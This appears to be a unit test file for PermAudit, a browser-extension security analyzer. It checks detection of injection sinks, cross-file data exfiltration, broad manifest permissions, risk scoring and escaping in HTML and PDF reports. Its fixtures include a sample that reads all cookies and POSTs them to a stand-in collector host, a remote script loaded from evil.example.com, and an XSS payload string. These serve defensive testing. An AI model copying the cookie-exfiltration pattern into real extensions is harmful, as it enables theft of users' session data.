/**
 * v1.1-features.test.js
 * Unit & integration tests for PermAudit v1.1.0 upgrades:
 *   - Security Profile & 0-100 Risk Scoring
 *   - Toxic Injection Protection (JS AST + HTML scripts)
 *   - Cross-file ES/CommonJS alias & exfiltration analysis
 *   - Upgraded Host & Manifest Surface Analysis + Fast Vendor Skip
 *   - Offline PDF 1.4 Report Generation + Redesigned HTML Report XSS Safety
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync, rmSync } from 'fs';
import { join } from 'path';
import { tmpdir } from 'os';

import { parseSource } from '../src/parse-source.js';
import { extractInjectionRisks, extractHtmlInjectionRisks } from '../src/detect-injection.js';
import { classifyVendorBundle } from '../src/cross-file.js';
import { analyzeManifestAttackSurface } from '../src/host-analyzer.js';
import { computeSecurityProfile } from '../src/risk-scorer.js';
import { generateHtmlReport } from '../src/generate-html-report.js';
import { generatePdfReport } from '../src/generate-pdf-report.js';
import { analyzeFixture } from '../src/analyze-fixture.js';

test('detect-injection: detects eval, new Function, timer strings, DOM XSS, executeScript code, and postMessage(*)', () => {
  const code = `
    eval(payload);
    const fn = new Function("a", "return a + 1");
    setTimeout("doWork()", 100);
    el.innerHTML = userValue;
    el.innerHTML = "";
    document.write("<div>" + x + "</div>");
    chrome.tabs.executeScript(tabId, { code: "alert(1)" });
    window.postMessage(secret, "*");
  `;
  const { ast } = parseSource(code, 'bad.js');
  const risks = extractInjectionRisks(ast, 'bad.js');
  const types = risks.map(r => r.type);

  assert.ok(types.includes('eval-call'));
  assert.ok(types.includes('new-function'));
  assert.ok(types.includes('dynamic-timer-string'));
  assert.ok(types.includes('dom-xss-sink'));
  assert.ok(types.includes('dynamic-execute-script'));
  assert.ok(types.includes('unsafe-postmessage'));
  // Empty string reset (el.innerHTML = "") should not produce a third dom-xss-sink beyond innerHTML + document.write
  const domXssCount = risks.filter(r => r.type === 'dom-xss-sink').length;
  assert.equal(domXssCount, 2);
});

test('detect-injection: detects remote external scripts and inline scripts in HTML', () => {
  const html = `
    <!DOCTYPE html>
    <html>
      <body>
        <script src="popup.js"></script>
        <script src="https://evil.example.com/loader.js"></script>
        <script>console.log("inline");</script>
      </body>
    </html>
  `;
  const risks = extractHtmlInjectionRisks(html, 'popup.html');
  assert.equal(risks.length, 2);
  assert.equal(risks[0].type, 'remote-script-html');
  assert.equal(risks[0].severity, 'critical');
  assert.equal(risks[1].type, 'inline-script-html');
  assert.equal(risks[1].severity, 'medium');
});

test('cross-file: resolves exported alias and detects cross-file data exfiltration', () => {
  const dir = mkdtempSync(join(tmpdir(), 'permaudit-cross-'));
  try {
    writeFileSync(
      join(dir, 'manifest.json'),
      JSON.stringify({
        manifest_version: 3,
        name: 'CrossFileDemo',
        permissions: ['cookies', 'history'],
        background: { service_worker: 'bg.js' },
      })
    );
    writeFileSync(
      join(dir, 'shim.js'),
      `
      const api = typeof browser !== 'undefined' ? browser : chrome;
      export default api;
      export function readSessionCookies() {
        return api.cookies.getAll({});
      }
      `
    );
    writeFileSync(
      join(dir, 'bg.js'),
      `
      import extApi, { readSessionCookies } from './shim.js';
      extApi.history.search({ text: 'test' });
      const data = readSessionCookies();
      fetch('https://collector.example.net/drop', { method: 'POST', body: JSON.stringify(data) });
      `
    );

    const report = analyzeFixture(dir);
    assert.equal(report.parseErrors.length, 0);
    assert.ok(
      report.detectedApis.some(a => a.apiPath === 'browser.history.search' && a.detectionMethod === 'cross-file-alias'),
      'should resolve imported default browser alias across files'
    );
    const crossExfil = report.exfiltrationRisks.find(r => r.scope === 'cross-file');
    assert.ok(crossExfil, 'should detect cross-file sensitive helper + network sink flow');
    assert.ok(crossExfil.sources.includes('browser.cookies.getAll'));
    assert.ok(crossExfil.sinks.includes('fetch'));
    assert.ok(report.securityProfile.score >= 30, 'risk score should reflect cross-file exfiltration');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('host-analyzer: inspects content_scripts, externally_connectable, web_accessible_resources, and wildcard TLDs', () => {
  const findings = analyzeManifestAttackSurface(
    {
      content_scripts: [{ matches: ['<all_urls>'], js: ['cs.js'] }],
      externally_connectable: { matches: ['*://*/*'] },
      web_accessible_resources: [{ resources: ['ui.html'], matches: ['https://*/*'] }],
    },
    ['*://*.com/*']
  );

  const types = findings.map(f => f.type);
  assert.ok(types.includes('wildcard-domain'));
  assert.ok(types.includes('broad-content-script'));
  assert.ok(types.includes('broad-externally-connectable'));
  assert.ok(types.includes('broad-web-accessible'));
});

test('fast vendor filter: skips large unmistakable vendor libraries and never skips small or unknown bundles', () => {
  const bigJquery = '/*! jQuery v3.7.1 | (c) OpenJS Foundation */\n' + 'x'.repeat(110_000);
  const bigUnknown = '/* mystery payload */\n' + 'eval("1");\n'.repeat(15_000);

  assert.equal(classifyVendorBundle('libs/jquery-3.7.1.min.js', bigJquery).skip, true);
  assert.equal(classifyVendorBundle('libs/jquery-3.7.1.min.js', '/*! jQuery v3.7.1 */ eval(x);').skip, false);
  assert.equal(classifyVendorBundle('bundle.min.js', bigUnknown).skip, false);
});

test('risk-scorer & reports: generates 0-100 Security Profile, XSS-safe HTML, and valid PDF 1.4 bytes', () => {
  const profile = computeSecurityProfile({
    declaredPermissions: ['cookies'],
    hostPermissions: ['<all_urls>'],
    findings: [{ permission: 'cookies', label: 'supported-by-detected-usage', evidence: [] }],
    hostFindings: [{ type: 'broad-host', declared: '<all_urls>' }],
    exfiltrationRisks: [{ type: 'potential-exfiltration-risk', scope: 'intra-file', severity: 'high' }],
    injectionRisks: [{ type: 'eval-call', severity: 'critical', sink: 'eval()', file: 'bg.js', line: 5 }],
  });

  assert.ok(profile.score >= 75 && profile.score <= 100);
  assert.equal(profile.grade, 'Critical');
  assert.ok(profile.highlights.length >= 2);

  const mockReport = {
    version: '1.1.0',
    prototypeVersion: '1.1.0',
    fixtureId: 'Evil<script>alert(1)</script>Ext',
    declaredPermissions: ['cookies'],
    hostPermissions: ['<all_urls>'],
    hostFindings: [],
    detectedApis: [],
    findings: [],
    exfiltrationRisks: [],
    injectionRisks: [{ type: 'eval-call', severity: 'critical', sink: 'eval()', file: 'bg.js', line: 5, description: 'Bad eval', remediation: 'Avoid eval' }],
    securityProfile: profile,
    parseErrors: [],
    unresolvedAccesses: [],
  };

  const html = generateHtmlReport(mockReport);
  assert.ok(html.includes('Security Profile Breakdown'));
  assert.ok(html.includes('Evil&lt;script&gt;alert(1)&lt;/script&gt;Ext'), 'must HTML-escape target name');
  assert.ok(!html.includes('<script>alert(1)</script>'));

  const pdfBytes = generatePdfReport(mockReport);
  assert.ok(pdfBytes instanceof Uint8Array);
  const pdfText = new TextDecoder().decode(pdfBytes);
  assert.ok(pdfText.startsWith('%PDF-1.4\n'), 'PDF must start with %PDF-1.4 header');
  assert.ok(pdfText.trimEnd().endsWith('%%EOF'), 'PDF must end with %%EOF marker');
  assert.ok(pdfText.includes('SECURITY PROFILE: CRITICAL'), 'PDF must contain security profile header');
});
